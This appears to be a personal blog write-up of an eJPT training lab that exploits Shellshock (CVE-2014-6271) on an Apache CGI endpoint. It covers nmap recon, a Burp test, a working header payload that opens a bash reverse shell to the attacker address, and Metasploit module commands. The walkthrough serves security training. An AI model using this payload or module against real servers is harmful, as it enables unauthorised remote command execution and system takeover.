---
title: "SHELLSHOCK - eJPT lab"
date: 2026-12-22 10:00:00 +0700
categories: [eJPT, Web]
tags: [shellshock, rce, cve-2014-6271]
# image: /assets/img/posts/box-name/cover.png
---

> Exploiting Shellshock (CVE-2014-6271) on an Apache CGI endpoint to get a reverse shell.
{: .prompt-info }

## Overview
Shellshock is a vulnerability in the Bash Shell that allow an attacker to execute remote arbitrary commands via Bash, consequently allowing an attacker to obtain remote access to the target system via reverse shell

- **Target:** `192.115.159.3`	
- **Attacker:** `192.115.159.2`
- **OS:** Linux

## Recon

```bash
sudo nmap -Pn -sS -sV 192.115.159.3 
```


![Nmap scan](/assets/posts/shellshock/nmap.png)
_Nmap results_

## Enumeration

Port 80 are open, currently running Apache httpd 2.4.6 (Unix). Browsing the site revealed a CGI endpoint at "/gettime.cgi", which is a signal for a shellshock test. 
![Site Browsing](/assets/posts/shellshock/browser.png) 
_The website is running on firefox_

## Vulnerability

Let's run an nmap http-shellshock script to confirm it .

![script scan](/assets/posts/shellshock/confirm.png)
_The web server is confirmed to be vulnerable to shellshock_

## Exploitation

Let's open burp suite and send the /gettime.cgi request to the repeater. After that, I tested it with a simple payload to cat out /etc/passwd and IT WORKS !!! 
![payload](/assets/posts/shellshock/payload.png)
_Payload test_

## Proof / Loot
The payload works so let's make a reverse shell to our attacker machine.
```bash
() { :; }; echo; echo; /bin/bash -c 'bash -i >& /dev/tcp/192.115.159.2/1234 0>&1'
```

![reverse_shell](/assets/posts/shellshock/reverse_shell.png)

## Alternative 
Metasploit Framework also have exploitation for shellshock also 

```
use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS 192.206.189.3
set TARGETURI /gettime.cgi
set LHOST 192.206.189.2
exploit
```

This returned a meterpreter session as `daemon`.
## Lessons Learned
- A `.cgi` endpoint plus an old Bash is the Shellshock tell. Test it before anything else.
- The payload runs in an HTTP header, most reliably `User-Agent`.
- For a reverse shell, start the listener first and set the callback to the correct attacker interface, or the request returns instead of hanging and nothing connects.
